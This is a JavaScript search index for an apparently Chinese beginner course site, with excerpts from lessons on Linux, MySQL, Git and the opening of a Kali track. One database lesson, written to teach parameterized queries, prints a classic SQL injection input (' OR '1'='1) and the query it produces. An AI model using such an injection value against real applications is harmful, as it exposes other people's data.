window.SEARCH_INDEX = [
 {
  "t": "操作系统是什么",
  "s": "计算机基础 · Windows、Linux、Ubuntu 到底谁是谁",
  "u": "pages/02-os.html",
  "k": " 操作系统是什么 你可能听过 Windows、Linux、macOS——它们是「操作系统」。但这四个字到底指什么？ 一句话 操作系统是「硬件」和「你」之间的中间人。 你点鼠标、按键盘，硬件听不懂。真正干活的是 CPU、内存、硬盘，但它们只会执行机器指令。 操作系统负责把「你想做什么」翻译成「硬件怎么做」。 它具体管什么 它管的事 大白话 进程管理 决定哪个程序先跑、跑多久 内存管理 谁用哪块内存，用完收回 文件管理 文件存在哪、怎么找 设备管理 键盘鼠标显卡怎么用 用户与权限 谁能动什么 常见的操作系统 名字 谁在用 特点 Windows 绝大多数个人电脑 图形界面友好，软件多 macOS 苹果电脑 封闭但省心 Linux 服务器、开发、嵌入式 开源、免费、可定制 Android / iOS 手机 手机上的系统，安卓底层是 Linux ::: tip 关键认知 Android 也是 Linux。 你的手机里就装着一个 Linux 内核，只是上面套了一层手机的界面。 ::: 操作系统是分层的 ┌──────────────────────────┐ │ 你点的图标、开的窗口 │ ← 应用 / 桌面环境 ├──────────────────────────┤ │ 操作系统内核 [[内核]] │ ← 调度 CPU、管内存 ├──────────────────────────┤ │ 硬"
 },
 {
  "t": "Linux 与发行版",
  "s": "计算机基础 · 为什么 Linux 有几百个版本",
  "u": "pages/03-linux.html",
  "k": " Linux 与发行版 「我听说 Linux，但没见过有人用。」——其实你天天在用它，只是没看见。 Linux 是什么 严格说， Linux 只是一个内核 ——负责调度 CPU、管理内存的那部分核心代码。 它由 Linus Torvalds 在 1991 年发布，开源，任何人都能免费使用和修改。 但 只有内核是没法用的 ：没有文件管理器、没有浏览器、没有安装软件的工具。 于是有人把「内核 + 一堆软件」打包在一起，做成了可以直接安装的完整系统—— 这就叫发行版 。 发行版 = 「套壳」的 Linux 打个比方： 比方 对应 发动机图纸 Linux 内核 按图纸造出的不同车型 各个发行版 车内装修 桌面环境 车上装的 App 软件 「Linux」是图纸，「Ubuntu」是其中一款车。 常见发行版 发行版 谁在用 特点 Ubuntu 开发者、服务器、新手 最流行，资料最多（你现在用的） Debian 求稳的场景 Ubuntu 的老爹，更保守 Fedora 喜欢新技术的人 红帽的上游 CentOS / Rocky 企业服务器 长期支持 Arch 折腾党 全手动，学得快也崩得快 Kali 安全测试 预装渗透工具 其中 Ubuntu 基于 Debian ，用得是同一套软件包格式（ .deb ）和同一个安装命令 apt 。 为什么你从没见过 因为 Linux 不在「卖电脑的柜台」上： 买电脑，"
 },
 {
  "t": "虚拟机与快照",
  "s": "计算机基础 · 装一台可以随便炸的电脑",
  "u": "pages/04-vm.html",
  "k": " 虚拟机与快照 这一篇解决一个非常实际的问题： 我想试一个系统，又不想重装电脑。 虚拟机是什么 用软件在电脑里「假装」出另一台电脑。 它有自己独立的硬盘、内存、网卡——在它看来，自己就是一台完整的电脑。而对你的 Windows 来说，它只是 一个程序窗口 。 和真机的区别 真机 虚拟机 硬件 真实存在的 软件模拟的 坏了 麻烦 删掉重装 装系统 要 U 盘、要重启 挂个镜像文件就行 快照 没有 有 性能 100% 60%~90% 两种「装 Linux」的方式 你机器上其实有两种，差别很大： [[虚拟机]]（VirtualBox） [[WSL]] 独立性 完全独立的一台电脑 和 Windows 深度共享 文件互通 要额外配置 直接能读写 C 盘 快照 有 没有 启动速度 十几秒 零点几秒 适合 做实验、装别的系统 日常敲命令、写代码 一句话：WSL 是顺手就用的，虚拟机是拿来折腾的。 快照：虚拟机最有用的功能 快照 = 把「这一刻的整台机器」冻结下来。 拍一张之后，你怎么改都行；搞坏了，退回去，三十秒复原。 原理 快照那一刻 → 原磁盘变成只读 之后所有写入 → 记到一个新的「差异文件」里 所以拍快照是 瞬间完成 ——不用复制几十 GB。 使用流程 操作 怎么做 拍快照 选中虚拟机 → 快照标签 → 生成 → 起名字 恢复 选中快照 → 恢复 删除 选中 → 删除 → 合并 ::: "
 },
 {
  "t": "桌面环境",
  "s": "计算机基础 · XFCE 和 GNOME 的区别",
  "u": "pages/05-desktop.html",
  "k": " 桌面环境 你可能以为「装了系统就有桌面」。其实不是—— 桌面是另外一层软件。 桌面环境是什么 [[操作系统]]本身只有内核和命令行。你看到的任务栏、开始菜单、窗口边框、右键菜单—— 全是桌面环境画的 。 Windows 里对应的东西叫 explorer.exe （资源管理器外壳）。你把它关了，Windows 就只剩个黑屏加任务管理器。 常见的桌面环境 名字 特点 谁在用 GNOME 现代、华丽、动画多 Ubuntu 默认 XFCE 轻量、老派、省资源 老电脑、远程桌面 KDE Plasma 最像 Windows、可定制性极强 喜欢折腾外观的人 MATE GNOME 2 的延续，稳 传统风格爱好者 LXQt 极轻 极低配设备 你机器上的两个 小蓝（WSL） 小紫（虚拟机） 桌面环境 XFCE GNOME 壁纸颜色 蓝色（带 XFCE 的老鼠） 紫红色 找应用 左上角「所有应用程序」 左下角九宫格 同一个 Ubuntu，穿了两件不同的衣服。 桌面环境是可以换的 bash sudo apt install xfce4 装上 XFCE sudo apt install ubuntu desktop 装回 GNOME 它们 不绑定系统 ：同一种桌面可以装在 Ubuntu、Debian、Fedora 上。 ::: tip 为什么远程桌面爱用 XFCE 因为它轻。远程桌面传的是画面，越简单的桌"
 },
 {
  "t": "Linux 学习路线",
  "s": "Linux 课程 · 八课，从小蓝/小紫开始",
  "u": "pages/linux00-track.html",
  "k": " Linux 学习路线：从\"打开终端\"到能管一台服务器 你已经有 WSL 和虚拟机了。 这门课教你真正把它用起来。 ![八课，从小蓝小紫开始](../assets/img/c linux.svg) 一、这门课假设你什么都不会 如果你： 打开终端只会发呆 不知道 ls 、 cd 是什么 觉得 Linux 是\"大佬才用的东西\" 这门课从\"终端里第一个命令\"开始。 ::: tip 你已经有的环境 之前的 WSL（ 小蓝 ）和虚拟机（ 小紫 ）就是现成的 Linux。 不用再装任何东西，直接开练。 ::: 二、学完能做什么 阶段 能力 第 1~3 课 能在终端里自由操作文件 第 4~5 课 能管权限、装软件 第 6~7 课 能看进程、查网络问题 第 8 课 能自己搭一个网站服务 三、课程顺序 课 标题 学完你会 01 [认识 Linux，打开终端](linux01 intro.html) 敲出第一个命令 02 [文件与目录](linux02 files.html) 自由地建、拷、移、删 03 常用命令 20 条够用 90% 的命令 04 权限与用户 看懂 rwx ，会用 sudo 05 装软件 apt、换源、装第三方 06 进程与服务 看谁在跑、怎么重启 07 网络与远程 SSH、端口、排错 08 实战：搭网站 用 nginx 跑起一个站点 四、你需要准备 准备 说明 WSL（小蓝）或虚拟"
 },
 {
  "t": "第 1 课：认识 Linux",
  "s": "Linux 课程 · 终端、pwd、ls、cd、读报错",
  "u": "pages/linux01-intro.html",
  "k": " 第 1 课：认识 Linux，打开终端 这一课结束时， 你会在终端里敲出第一条命令，并看懂它的结果。 这一课在整条路的哪里 第1课 认识Linux ← 你在这里 第2课 文件与目录 第3课 常用命令 一、Linux 到底是什么 一个操作系统 ，和 Windows 平级。 Windows Linux 谁做的 微软 社区（开源） 界面 图形为主 命令行为主 用在哪 个人电脑 服务器几乎全是它 花钱 要授权 免费 你去访问的任何网站，后台服务器大概率跑着 Linux。 二、为什么学了有用 场景 用得上 部署网站 服务器都是 Linux 找工作 后端/运维/测试都要求 Docker 容器就是 Linux 折腾开发环境 WSL 就是 Linux 不学它，你的技术栈就有个断层。 三、打开终端 你有三个地方能进： ① WSL（小蓝）—— 推荐 Windows 开始菜单搜 Ubuntu 或 WSL ，点开。 ② 虚拟机（小紫） 打开 VirtualBox → 启动 Ubuntu Test → 桌面打开终端（ Ctrl + Alt + T ）。 ③ Windows Terminal 装过的话，下拉菜单里选 Ubuntu。 ::: tip 建议用 WSL 启动快、和 Windows 文件互通、不用开虚拟机。 日常练习用 WSL 就够。 ::: 四、终端长什么样 打开后你会看到类似： cs549@QI"
 },
 {
  "t": "第 2 课：文件与目录",
  "s": "Linux 课程 · mkdir、cp、mv、rm、find",
  "u": "pages/linux02-files.html",
  "k": " 第 2 课：文件与目录 上一课只会看。 这一课开始动手建、拷、移、删。 这一课在整条路的哪里 第1课 认识Linux 第2课 文件与目录 ← 你在这里 第3课 常用命令 一、先理解 Linux 的目录结构 Windows 是 C:\\ 、 D:\\ 各自一棵树。 Linux 只有一棵树，根是 / 。 / 根目录 ├── home/ 普通用户的家 │ └── cs549/ 你的家目录（= ~） ├── etc/ 配置文件 ├── var/ 日志、网站文件 ├── usr/ 程序 ├── tmp/ 临时文件 ├── root/ root 用户的家 └── bin/ 基本命令 ::: tip 记住四个就够 目录 放什么 /home/你 你的文件（ ~ ） /etc 配置 /var/log 日志 /tmp 临时 ::: 二、路径的两种写法 bash /home/cs549/Documents 绝对路径：从 / 开始 Documents 相对路径：从当前位置开始 ./Documents 同上（. 表示当前目录） ../Downloads .. 表示上一级 符号 含义 / 根目录 ~ 家目录 . 当前目录 .. 上一级 上次的目录（只用于 cd） 三、建目录： mkdir bash mkdir 项目 建一个 mkdir 图片 文档 音乐 建多个 mkdir p a/b/c 一次建多层（父目录不存"
 },
 {
  "t": "第 3 课：常用命令",
  "s": "Linux 课程 · 管道、重定向、通配符、打包",
  "u": "pages/linux03-commands.html",
  "k": " 第 3 课：常用命令 前两课会了十来个。 这一课补齐日常真的会用到的那一套。 这一课在整条路的哪里 第2课 文件与目录 第3课 常用命令 ← 你在这里 第4课 权限与用户 一、 man ：忘了怎么用就查它 bash man ls 查看 ls 的说明书 man k 关键字 搜索相关命令 命令 help 大多数命令都支持 按 q 退出。 ::: tip 别背参数 Linux 命令 thousands 个参数，没人全记得住。 会查 man 才是真会。 ::: 二、查看与搜索（4 条） bash ls lah 详细列表，人性化大小 du sh 目录 目录多大多（disk usage） df h 磁盘用了多少 tree 树状显示（要装） 命令 看什么 du sh 当前目录下每个东西多大 df h 各分区剩余空间 find . name \" .log\" 找文件 grep rn \"错误\" . 在目录里搜内容（ r 递归， n 行号） 三、管道：把命令接起来 这是 Linux 最精髓的东西。 bash 命令1 命令2 意思是 ：命令 1 的输出，变成命令 2 的输入。 常用组合 bash ls wc l 这个目录有几个文件 ps aux grep nginx 找 nginx 进程 cat 文件.txt grep \"错误\" 在文件里找 history grep git 找历史里的 git 命令 d"
 },
 {
  "t": "第 4 课：权限与用户",
  "s": "Linux 课程 · rwx、chmod、chown、sudo",
  "u": "pages/linux04-permission.html",
  "k": " 第 4 课：权限与用户 Permission denied 是新手遇到最多的报错。 这一课把它彻底讲清。 这一课在整条路的哪里 第3课 常用命令 第4课 权限与用户 ← 你在这里 第5课 装软件 一、先看权限长什么样 bash ls l 输出： rwxr xr 1 cs549 cs549 1024 12月 5 10:00 脚本.sh drwxr xr x 2 cs549 cs549 4096 12月 5 09:00 文档 第一列那 10 个字符就是权限。 rwx r x r ↑ ↑ ↑ ↑ 类型 所有者 组 其他人 位置 是谁 第 1 位 类型（ 文件， d 目录， l 链接） 第 2~4 位 所有者 （user） 第 5~7 位 所属组 （group） 第 8~10 位 其他人 （others） 二、rwx 各是什么 字母 数字 对文件 对目录 r 4 读内容 能列出内容 w 2 改内容 能删/建文件 x 1 执行 能进入 ::: warn 目录的 x 很关键 目录没有 x ，你连 cd 都进不去。 没有 r 则列不出内容（但知道路径还是能进）。 ::: 三、数字法（最常用） rwx = 4+2+1 = 7 rw = 4+2 = 6 r x = 4+1 = 5 r = 4 = 4 = 0 = 0 bash chmod 755 文件 拆开： 7 → 所有者 rwx（读写执行） 5"
 },
 {
  "t": "第 5 课：装软件",
  "s": "Linux 课程 · apt、换源、deb、snap",
  "u": "pages/linux05-software.html",
  "k": " 第 5 课：装软件 Linux 里装软件 不是下载 exe 双击 ，而是从\"软件仓库\"装。 这一课在整条路的哪里 第3课 常用命令 第4课 权限与用户 第5课 装软件 ← 你在这里 第6课 进程与服务 一、为什么不是\"下载安装包\" Windows：浏览器下载 exe → 双击 → 下一步。 Linux：告诉系统\"我要装 xxx\"，它自己从仓库下载并装好。 好处 说明 自动处理依赖 不用一个个装 统一升级 一条命令全更新 来源可信 官方仓库有签名 这套机制叫\"包管理器\"。 二、apt：Ubuntu 用的 bash sudo apt update 更新\"有哪些软件可装\"的清单 sudo apt install nginx 安装 sudo apt remove nginx 卸载 sudo apt purge nginx 卸载 + 删配置 sudo apt search 关键词 搜 sudo apt show nginx 看详情 sudo apt upgrade 升级已装的 ::: warn update 和 upgrade 不一样 apt update ：更新 清单 （不装任何东西） apt upgrade ： 真的升级 已装的软件 装东西前先 update，不然可能装到旧版本。 ::: 三、换国内源（很重要） 默认源在国外，下载慢。 bash 先备份 sudo cp /etc/apt"
 },
 {
  "t": "第 6 课：进程与服务",
  "s": "Linux 课程 · ps/kill、systemd、写 service",
  "u": "pages/linux06-process.html",
  "k": " 第 6 课：进程与服务 软件装了， 但它有没有在跑？怎么让它开机自动跑？ 这一课在整条路的哪里 第4课 权限与用户 第5课 装软件 第6课 进程与服务 ← 你在这里 第7课 网络与远程 一、进程是什么 一个正在运行的程序 = 一个进程。 bash ps aux 输出每行一个进程： USER PID %CPU %MEM COMMAND root 1 0.0 0.1 /sbin/init cs549 1234 0.5 2.0 node index.js 列 意思 USER 谁在跑 PID 进程编号（管理它要用） %CPU / %MEM 占用 COMMAND 命令 二、找进程 bash ps aux grep node 找 node 进程 pgrep a node 同上，更简洁 grep 会把 grep 自己也列出来 （因为命令里含 node），可以忽略。 三、实时看：top / htop bash top 自带 htop 更好看（sudo apt install htop） 按键（top 里） 作用 P 按 CPU 排序 M 按内存排序 q 退出 htop 直接支持鼠标点、F 键操作。 四、结束进程 bash kill 1234 礼貌地请求结束（SIGTERM） kill 9 1234 强制杀（SIGKILL） pkill node 按名字杀 killall node 全部同名 ::"
 },
 {
  "t": "第 7 课：网络与远程",
  "s": "Linux 课程 · ip/ss、SSH 免密、防火墙",
  "u": "pages/linux07-network.html",
  "k": " 第 7 课：网络与远程 服务器在机房/云端， 你要从自己电脑连过去。 这一课在整条路的哪里 第5课 装软件 第6课 进程与服务 第7课 网络与远程 ← 你在这里 第8课 实战：搭网站 一、看自己的网络 bash ip addr 看所有网卡和 IP ip addr show eth0 只看某块网卡 hostname I 只要 IP 输出里找 inet 192.168.x.x ，那就是你的 IP。 ::: tip WSL 里的 IP WSL 是虚拟网卡，IP 是内部的（通常 172.x.x.x ）。 从 Windows 访问 WSL 的服务用 localhost 就行 （WSL2 会自动转发）。 ::: 二、看端口：谁在监听 bash ss lntp 参数 意思 l 监听中 n 显示端口号（不解析成名字） t TCP p 显示进程 输出： State Local Address:Port Process LISTEN 0.0.0.0:80 users:((\"nginx\",pid=1234)) 0.0.0.0:80 表示\"所有网卡都能访问 80 端口\"。 ::: warn 127.0.0.1 和 0.0.0.0 的区别 127.0.0.1:3000 → 只有本机能访问 0.0.0.0:3000 → 局域网内其他机器也能访问 服务\"外面连不上\"，很多时候是绑在了 127.0.0.1。 :"
 },
 {
  "t": "第 8 课：实战搭网站",
  "s": "Linux 课程 · nginx 跑起一个站点",
  "u": "pages/linux08-deploy.html",
  "k": " 第 8 课：实战——用 nginx 跑一个网站 前七课都是零件。 这一课把它们装成一台能用的网站服务器。 这一课在整条路的哪里 第6课 进程与服务 第7课 网络与远程 第8课 实战：搭网站 ← 终点 一、目标 在 Linux 上： 1. 装 nginx 2. 放一个自己的网页 3. 让局域网能访问 4. 会看日志、会排错 二、第一步：装 nginx bash sudo apt update sudo apt install nginx 装完自动就启动了。 验证： bash systemctl status nginx ss lntp grep 80 curl http://localhost 会返回一段 HTML（nginx 的欢迎页）。 ::: tip 也可以访问看看 Windows 浏览器打开 http://localhost:80 。 WSL2 会自动转发到 Windows 的 localhost。 ::: 三、第二步：放自己的网页 nginx 的默认网站目录 ： bash ls /var/www/html 把里面的 index.nginx debian.html 换成你自己的： bash sudo rm /var/www/html/index.nginx debian.html sudo tee /var/www/html/index.html /dev/null <<'"
 },
 {
  "t": "数据库学习路线",
  "s": "数据库课程 · 五课，从建表到程序读写",
  "u": "pages/db00-track.html",
  "k": " 数据库学习路线：从\"表格\"到能存能查 程序要记住东西， 靠的就是数据库。 ![五课，从建表到程序读写](../assets/img/c db.svg) 一、这门课假设你什么都不会 如果你： 没写过一行 SQL 不知道\"表\"\"主键\"\"外键\"是什么 装过 MySQL 但只会点开界面 这门课从\"为什么需要数据库\"开始。 二、学完能做什么 阶段 能力 第 1~2 课 能建表、插数据、查数据 第 3 课 能增删改、会统计 第 4 课 能设计一个合理的表结构 第 5 课 能用程序读写数据库 三、课程顺序 课 标题 学完你会 01 [数据库和表是什么](db01 basic.html) 建出第一张表 02 [查询：把数据问出来](db02 query.html) 会写 SELECT 03 [增删改与统计](db03 change.html) 会改数据、会做报表 04 [设计表结构](db04 design.html) 会画一张合理的表 05 [用程序操作数据库](db05 python.html) Python 读写 MySQL 四、你需要准备 准备 说明 MySQL 你已经有 Docker 里的 mysql 容器 一个客户端 命令行或 Workbench 都行 每天 1 小时 五课，五天 ::: tip 已经在跑了 之前的 mysql 容器还在的话： bash docker start my"
 },
 {
  "t": "第 1 课：数据库和表",
  "s": "数据库课程 · 建库建表、数据类型、主键",
  "u": "pages/db01-basic.html",
  "k": " 第 1 课：数据库和表是什么 你肯定用过 Excel。 数据库就是\"更严格的 Excel\"。 这一课在整条路的哪里 第1课 数据库和表 ← 你在这里 第2课 查询 第3课 增删改 一、先看不用数据库的痛 用 Excel 存学生成绩： 姓名 班级 语文 数学 张三 一班 85 92 李四 一班 78 88 刚开始没问题。但需求一来： 需求 Excel 的困境 两个人同时改 后保存的覆盖前面的 查\"一班数学 90 分以上\" 手动筛，几万行要等 删了一个学生 别的表里还留着他的记录 程序崩了 写到一半，文件损坏 保证\"A 扣钱 B 加钱\" 做不到 数据库就是来解决这五件事的。 二、数据库的三个层次 一个 MySQL 服务（server） └── 数据库 database（比如 school） └── 表 table（比如 student） ├── 列 column：id, name, class, score └── 行 row：一条记录 MySQL 服务 = 一栋楼 数据库 = 一个房间 表 = 一个柜子 行 = 一份档案 列 = 档案上的栏目 三、连接到 MySQL bash docker exec it mysql mysql u root p 输密码后进入： mysql 看到这个提示符，说明连上了。 sql SHOW DATABASES; 有哪些数据库 CREATE DATAB"
 },
 {
  "t": "第 2 课：查询",
  "s": "数据库课程 · SELECT、WHERE、排序、分页",
  "u": "pages/db02-query.html",
  "k": " 第 2 课：查询——把数据问出来 数据库的本事， 八成在\"查\"。 这一课在整条路的哪里 第1课 数据库和表 第2课 查询 ← 你在这里 第3课 增删改 一、 SELECT 的三个基本部分 sql SELECT 列 FROM 表 WHERE 条件; sql SELECT name, score FROM student WHERE age = 19; 读作 ：从 student 表里，找出年龄≥19 的，显示姓名和分数。 二、选列 sql SELECT FROM student; 所有列 SELECT name FROM student; 只显示 name SELECT name, score FROM student; 两列 列还能算： sql SELECT name, score + 5 AS bonus FROM student; AS 是给结果起别名。 ::: warn 别在生产环境用 SELECT 它会查出不用的列，浪费传输和内存。 明确写出你要哪几列。 ::: 三、条件： WHERE sql SELECT FROM student WHERE score = 90; SELECT FROM student WHERE name = '张三'; SELECT FROM student WHERE age = 18 AND score = 60; SELECT FROM s"
 },
 {
  "t": "第 3 课：增删改与统计",
  "s": "数据库课程 · UPDATE、GROUP BY、HAVING",
  "u": "pages/db03-change.html",
  "k": " 第 3 课：增删改与统计 查是最常用的， 但数据总得改。 这一课在整条路的哪里 第2课 查询 第3课 增删改与统计 ← 你在这里 第4课 设计表结构 一、插入： INSERT sql INSERT INTO student (name, age, score) VALUES ('周八', 20, 77); INSERT INTO student (name, age, score) VALUES ('吴九', 18, 88), ('郑十', 19, 63); 列和值要一一对应。 ::: warn 列名别漏写 sql INSERT INTO student VALUES ('周八', 20, 77); 按顺序全填，id 也得给 INSERT INTO student (name, age, score) VALUES (...); ✅ 推荐 ::: 二、更新： UPDATE sql UPDATE student SET score = 95 WHERE name = '张三'; UPDATE student SET score = score + 5 WHERE class = '一班'; UPDATE student SET age = 19, class = '二班' WHERE id = 3; ::: danger 忘了 WHERE 会改全表 sql UPDATE stude"
 },
 {
  "t": "第 4 课：设计表结构",
  "s": "数据库课程 · 一对多、多对多、外键",
  "u": "pages/db04-design.html",
  "k": " 第 4 课：设计表结构 能建表不等于会设计。 这一步决定了以后好不好改。 这一课在整条路的哪里 第3课 增删改 第4课 设计表结构 ← 你在这里 第5课 用程序操作 一、先看一个坏设计 需求 ：一个简单的博客。 sql CREATE TABLE article ( id INT PRIMARY KEY, title VARCHAR(200), author_name VARCHAR(50), author_email VARCHAR(100), category VARCHAR(50), tags VARCHAR(200) ); 问题在哪？ 问题 后果 作者信息重复存 作者改邮箱，要改几十篇 分类是字符串 拼错一个字母就多一个分类 标签塞一个字段 查\"带某标签的文章\"要 LIKE 没办法约束 可以存不存在的分类 二、正确的做法：拆表 user （用户） article （文章） category （分类） tag （标签） article_tag（文章 标签 的对应关系） 每个\"东西\"一张表，用 id 关联。 三、三类关系 ① 一对多 一个分类有多篇文章，一篇文章只属于一个分类。 sql CREATE TABLE category ( id INT PRIMARY KEY AUTO_INCREMENT, name VARCHAR(50) NOT NULL UNIQUE ); CR"
 },
 {
  "t": "第 5 课：用程序操作",
  "s": "数据库课程 · pymysql、参数化、事务",
  "u": "pages/db05-python.html",
  "k": " 第 5 课：用程序操作数据库 前面都在命令行里敲 SQL。 真实项目是程序在读写。 这一课在整条路的哪里 第4课 设计表结构 第5课 用程序操作 ← 终点 一、为什么不能拼字符串 新手常见写法： python sql = f\"SELECT FROM user WHERE name = '{name}'\" 问题 ：如果 name 是 ' OR '1'='1 ，SQL 变成： sql SELECT FROM user WHERE name = '' OR '1'='1' 查出所有用户。 这叫 SQL 注入，是最经典的漏洞。 ::: danger 唯一的正确做法 用参数化查询 ——SQL 里写 ? 或 %s ，值单独传。 python cursor.execute(\"SELECT FROM user WHERE name = %s\", (name,)) 永远不要用字符串拼 SQL。 ::: 二、装驱动 bash pip install pymysql 三、连接数据库 python import pymysql conn = pymysql.connect( host=\"127.0.0.1\", port=3306, user=\"root\", password=\"123456\", database=\"school\", charset=\"utf8mb4\" ) cursor = conn.cu"
 },
 {
  "t": "Git 学习路线",
  "s": "Git 课程 · 五课，从备份到协作",
  "u": "pages/git00-track.html",
  "k": " Git 学习路线：从\"改崩了怎么办\"到能协作 你肯定干过这事： 论文_最终版.docx 、 论文_真的最终版.docx …… ![五课，从备份到协作](../assets/img/c git.svg) 一、这门课假设你什么都不会 如果你： 没装过 Git 只会 git clone 一条命令 不知道\"提交\"\"分支\"是什么 这门课从\"为什么需要版本管理\"开始。 二、学完能做什么 阶段 能力 第 1~2 课 能建仓库、提交、回退到任意版本 第 3 课 能开分支、合并、解决冲突 第 4 课 能推送到 GitHub、和别人同步 第 5 课 能参与团队协作、写规范的提交 三、课程顺序 课 标题 学完你会 01 [为什么需要版本管理](git01 basic.html) 建仓库、提交第一个版本 02 [看懂历史与回退](git02 history.html) 查历史、撤销、找回丢失的提交 03 [分支与合并](git03 branch.html) 开分支、合并、解决冲突 04 [远程仓库与 GitHub](git04 remote.html) 推送、拉取、clone 05 [团队协作流程](git05 workflow.html) PR、提交规范、忽略文件 四、你需要准备 准备 说明 Git 官网下载，装完能用 git version 一个 GitHub 账号 第 4 课用 每天 1 小时 五"
 },
 {
  "t": "第 1 课：为什么需要版本管理",
  "s": "Git 课程 · init、add、commit、三个区域",
  "u": "pages/git01-basic.html",
  "k": " 第 1 课：为什么需要版本管理 这一课结束时， 你会做出第一个提交。 这一课在整条路的哪里 第1课 版本管理 ← 你在这里 第2课 历史与回退 第3课 分支 一、没有版本管理的痛 论文_初稿.docx 论文_修改版.docx 论文_最终版.docx 论文_真的最终版.docx 论文_老师看完版.docx 问题 ： 问题 后果 不知道哪版是最新 发错文件 改崩了想退回 找不回 想知道\"这段是谁写的\" 查不到 两个人同时改 覆盖 二、Git 存的是什么 Git 每次提交，存的是\"项目这一刻的完整样子\"（快照）。 提交1：a.txt(b) b.txt(c) 提交2：a.txt(b2) b.txt(c) c.txt(d) ← 完整快照 没变的文件不重复存，只指向同一个对象—— 所以又快又省空间。 ::: tip 为什么分支很便宜 分支只是一个\"指向某次提交的指针\"。 建一个分支 ≈ 写一个 41 字节的文件。 ::: 三、装 Git 官网 git scm.com 下载，一路下一步。 验证： bash git version 看到版本号就成了。 配身份（只做一次） bash git config global user.name \"张三\" git config global user.email \"zhangsan@example.com\" 这是每笔提交的作者信息。 bash git co"
 },
 {
  "t": "第 2 课：历史与回退",
  "s": "Git 课程 · log、diff、restore、reflog",
  "u": "pages/git02-history.html",
  "k": " 第 2 课：看懂历史与回退 Git 最大的价值， 是能回到任何一个时刻。 这一课在整条路的哪里 第1课 版本管理 第2课 历史与回退 ← 你在这里 第3课 分支 一、看历史 bash git log 详细 git log oneline 一行一条（最常用） git log oneline graph 带分支图 git log 3 最近 3 条 git log stat 带文件改动统计 输出： a1b2c3d (HEAD main) 增加第二行 d4e5f6a 第一次提交 符号 意思 a1b2c3d 提交哈希（前 7 位就够用） HEAD main 当前在 main 分支的这个位置 二、看某个提交改了什么 bash git show a1b2c3d 这次提交的完整改动 git show a1b2c3d stat 只看改了哪些文件 三、看\"还没提交\"的改动 bash git diff 工作区 vs 暂存区 git diff staged 暂存区 vs 最后一次提交 这是提交前最该看的——确认自己没把调试代码提交上去。 四、撤销的四种情况（按场景选） ① 改了文件，还没 add bash git restore a.txt 丢弃工作区的修改 ② 已经 add，还没 commit bash git restore staged a.txt 从暂存区撤出（改动还在） ③ 提交了，想撤销但保"
 },
 {
  "t": "第 3 课：分支与合并",
  "s": "Git 课程 · switch、merge、冲突",
  "u": "pages/git03-branch.html",
  "k": " 第 3 课：分支与合并 分支就是\"平行世界\"， 改坏了删掉就行。 这一课在整条路的哪里 第2课 历史与回退 第3课 分支与合并 ← 你在这里 第4课 远程仓库 一、为什么需要分支 main：永远是能跑的版本 ├── 做登录功能 → feature login └── 修个 bug → fix typo 每个功能一条分支，坏了不影响主干。 二、分支的本质 分支只是一个指向提交的指针。 main → C1 ← C2 ← C3 ↑ feature ← C4 ← C5 git checkout b feature 就是\"新建一个指针指向 C3\"。 所以创建分支几乎不花时间和空间。 三、基本操作 bash git branch 看所有分支（当前带 ） git branch feature 新建分支 git checkout feature 切换 git checkout b feature 新建并切换（最常用） git switch feature 新写法（推荐） git switch c feature 新写法：新建并切换 git branch d feature 删除已合并的分支 git branch D feature 强制删除 ::: tip checkout 有两个意思 老版本里 git checkout 既能切分支，又能还原文件。 新版本拆成了 switch （切分支）和 re"
 },
 {
  "t": "第 4 课：远程仓库",
  "s": "Git 课程 · remote、push、clone、SSH",
  "u": "pages/git04-remote.html",
  "k": " 第 4 课：远程仓库与 GitHub 本地仓库只是\"自己家\"， 远程是\"云端的备份 + 协作平台\"。 这一课在整条路的哪里 第3课 分支 第4课 远程仓库 ← 你在这里 第5课 团队协作 一、先理解两个概念 概念 说明 远程仓库 放在服务器上的仓库（GitHub/Gitee/公司 GitLab） origin 默认的远程名字（约定，不是必须） 本地和远程是两份独立的仓库 ，通过 push/pull 同步。 二、在 GitHub 建仓库 1. 登录 github.com 2. 右上角 + → New repository 3. 填名字（英文），选 Public/Private 4. ✅ 勾 Add a README（不然是空仓库） 5. Create 建好后页面会给一个地址： https://github.com/用户名/仓库名.git 三、关联并推送 bash git remote add origin https://github.com/用户名/仓库名.git git remote v 确认关联成功 git branch M main 确保主分支叫 main git push u origin main 第一次推送 u 是\"记住这个默认关系\"，之后直接 git push 就行。 ::: warn 第一次会要认证 不能用密码！要用 Token （Settings → Devel"
 },
 {
  "t": "第 5 课：团队协作",
  "s": "Git 课程 · PR、提交规范、回滚",
  "u": "pages/git05-workflow.html",
  "k": " 第 5 课：团队协作流程 一个人用 Git 是备份， 一群人用 Git 是工程。 这一课在整条路的哪里 第4课 远程仓库 第5课 团队协作 ← 终点 一、最常见的工作流：GitHub Flow 1. 从 main 开分支 2. 改代码、提交 3. 推上去、开 Pull Request 4. 别人 review 5. 合并到 main 6. 删掉分支 分支活不过几天。 二、Pull Request 是什么 PR = \"我改好了，请把我的分支合并进主干\"。 ① 推分支到 GitHub ② 网页上点 \"Compare & pull request\" ③ 写清楚：改了什么、为什么改 ④ 作者 review（提意见 / 要求改） ⑤ 改进 → 再 push（PR 自动更新） ⑥ 点 \"Merge pull request\" PR 描述模板 markdown 改了什么 修复了搜索框输入中文时闪退 为什么 输入法组合期间触发了 input 事件，v model 拿到空值 怎么测的 Chrome 120 + 微软拼音，输入\"测试\"不再闪退 关联 issue Closes 42 写上 Closes 42 ，合并后会自动关闭那个 issue。 三、先同步再开发（每天第一件事） bash git switch main git pull 拿到别人的改动 git switch c feature x 再"
 },
 {
  "t": "Kali 学习路线",
  "s": "Kali 与渗透测试 · 九篇，从装好到会用",
  "u": "pages/kali00-track.html",
